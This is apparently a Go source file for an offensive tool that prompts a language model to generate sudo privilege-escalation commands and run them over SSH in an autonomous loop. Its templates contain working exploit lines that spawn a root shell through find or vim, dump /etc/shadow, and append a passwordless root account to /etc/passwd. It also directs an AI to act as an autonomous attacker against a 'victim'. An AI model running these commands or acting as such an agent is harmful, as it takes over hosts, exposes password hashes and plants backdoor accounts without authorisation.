// Package llm implements LLM backends and prompt handling for gtfoai.
package llm

import (
	"fmt"
	"strings"
)

const (
	verifyTypeShellSpawn = "shell_spawn"
	verifyTypeFileRead   = "file_read"
	verifyTypeFileWrite  = "file_write"
)

func keywordExtractionPrompt(sudoOutput string) string {
	return fmt.Sprintf(`You are a security analysis assistant.
Given this sudo -l output, extract:
1. The main binary path that looks exploitable (e.g., /usr/bin/find)
2. 2-3 short keywords for searching GTFOBins (e.g., "shell escape", "file write")

Respond with JSON ONLY:
{"primary_binary": "/path", "keywords": ["kw1", "kw2"]}

sudo -l output:
%s

Response:`, sudoOutput)
}

func exploitGenerationPrompt(sudoOutput string, targetBinaries []string, ragContext, verifyType string) string {
	objective, exampleOne, exampleTwo := exploitPromptSpec(verifyType)
	return fmt.Sprintf(`You are a privilege escalation expert. The victim has the following sudo configuration:

SUDO -L OUTPUT:
%s

EXPLOITABLE BINARIES: %s
%s
OBJECTIVE:
%s

INSTRUCTIONS:
- For each binary listed above, output one exact shell command that meets the OBJECTIVE.
- Output one command per binary, prefixed with the binary path and a colon.
- Commands must be ready to paste into a terminal as a single line.
- If multiple steps are needed for one binary, combine them with && or ;

EXAMPLE OUTPUT:
%s
%s

COMMANDS:`, sudoOutput, strings.Join(targetBinaries, ", "), ragSection(ragContext), objective, exampleOne, exampleTwo)
}

func exploitGenerationPromptOllama(sudoOutput string, targetBinaries []string, ragContext, verifyType string) string {
	return "You output only exploit commands, one per binary. No explanations.\n\n" +
		exploitGenerationPrompt(sudoOutput, targetBinaries, ragContext, verifyType)
}

func ragSection(ragContext string) string {
	if ragContext == "" {
		return ""
	}
	return fmt.Sprintf("\nGTFOBins REFERENCE DATA:\n%s\n", ragContext)
}

// BuildDecisionPrompt builds the follow-up decision prompt for the exploit loop.
func BuildDecisionPrompt(sudoOutput, ragContext string, history []Turn, attemptsLeft int, forceExploit bool, verifyType string) string {
	actionRules := `AVAILABLE ACTIONS:
- exploit: Provide one single-line shell command intended to escalate privileges.
- recon: Provide one single-line read-only diagnostic command (examples: id, sudo -l, env, ls /usr/sbin).
`
	if forceExploit {
		actionRules = `AVAILABLE ACTIONS:
- exploit: REQUIRED. You must provide one single-line shell command intended to escalate privileges.
- recon: NOT AVAILABLE on this final attempt.
`
	}

	return fmt.Sprintf(`You are an autonomous privilege-escalation assistant operating in an iterative loop.

SUDO -L OUTPUT:
%s
%s
ATTEMPT HISTORY:
%s
ATTEMPTS LEFT AFTER THIS DECISION: %d
%s
EXPLOIT OBJECTIVE:
%s

REQUIREMENTS:
- Return JSON ONLY (no markdown, no extra text).
- "action" must be exactly "exploit" or "recon" (unless recon is disallowed above).
- "command" must be a SINGLE shell line that can run over SSH.
- If action is "exploit", command must satisfy the EXPLOIT OBJECTIVE above.
- If action is "recon", command must be read-only diagnostic (no file writes, no privilege changes).
- "reason" should briefly explain why this is the best next step based on history.

REQUIRED JSON FORMAT:
{
  "action": "exploit",
  "command": "sudo vim -c ':!id' -c ':q'",
  "reason": "Previous attempt used wrong flag; trying explicit exec"
}
`, sudoOutput, ragSection(ragContext), formatDecisionHistory(history), attemptsLeft, actionRules, decisionObjective(verifyType))
}

func formatDecisionHistory(history []Turn) string {
	if len(history) == 0 {
		return "(none yet)"
	}

	var b strings.Builder
	for i, turn := range history {
		if turn.Err != "" {
			_, _ = fmt.Fprintf(&b, "[%d] type=decision-error\n", i+1)
			_, _ = fmt.Fprintf(&b, "error=%s\n", turn.Err)
			_, _ = fmt.Fprintf(&b, "outcome=FAIL\n")
			continue
		}
		outcome := "FAIL"
		if turn.Success {
			if turn.Type == "exploit" {
				outcome = "SUCCESS"
			} else {
				outcome = "OK"
			}
		}
		output := strings.TrimSpace(turn.Output)
		if output == "" {
			output = "(empty)"
		}
		_, _ = fmt.Fprintf(&b, "[%d] type=%s\n", i+1, turn.Type)
		_, _ = fmt.Fprintf(&b, "command=%s\n", turn.Command)
		_, _ = fmt.Fprintf(&b, "output=%s\n", output)
		_, _ = fmt.Fprintf(&b, "outcome=%s\n", outcome)
	}
	return strings.TrimSpace(b.String())
}

func exploitPromptSpec(verifyType string) (objective, exampleOne, exampleTwo string) {
	switch strings.ToLower(strings.TrimSpace(verifyType)) {
	case verifyTypeFileRead:
		return `Use each allowed binary to read /etc/shadow and print its contents to stdout.
- Prefer LFILE-style file-read behavior (cat/read style).
- Do NOT spawn a shell or run /bin/sh.
- The command output should visibly contain /etc/shadow content.`,
			`/usr/bin/cat: sudo /usr/bin/cat /etc/shadow`,
			`/usr/bin/head: sudo /usr/bin/head -c 1G /etc/shadow`
	case verifyTypeFileWrite:
		return `Use each allowed binary to append exactly this line to /etc/passwd:
r00t::0:0::/root:/bin/sh
- Use file-write capability (LFILE-style write/append).
- Do NOT spawn a shell or run /bin/sh in the exploit step.
- RAG examples use LFILE as a placeholder variable — replace it with /etc/passwd in the actual command.`,
			`/usr/bin/tee: echo 'r00t::0:0::/root:/bin/sh' | sudo /usr/bin/tee -a /etc/passwd`,
			`/usr/bin/cp: TF=$(mktemp) && echo 'r00t::0:0::/root:/bin/sh' > "$TF" && sudo /usr/bin/cp "$TF" /etc/passwd`
	default:
		return `Obtain a root shell by executing /bin/sh (or equivalent) with elevated privileges.`,
			`/usr/bin/find: sudo /usr/bin/find . -exec /bin/sh \; -quit`,
			`/usr/bin/vim: sudo /usr/bin/vim -c ':!/bin/sh'`
	}
}

func decisionObjective(verifyType string) string {
	switch strings.ToLower(strings.TrimSpace(verifyType)) {
	case verifyTypeFileRead:
		return `For exploit actions, command must read /etc/shadow and print its contents.
Do NOT spawn a shell for this verification mode.`
	case verifyTypeFileWrite:
		return `For exploit actions, command must append this exact line to /etc/passwd:
r00t::0:0::/root:/bin/sh
Do NOT spawn a shell for this verification mode.`
	default:
		return `For exploit actions, command should spawn or execute a root shell (/bin/sh).`
	}
}
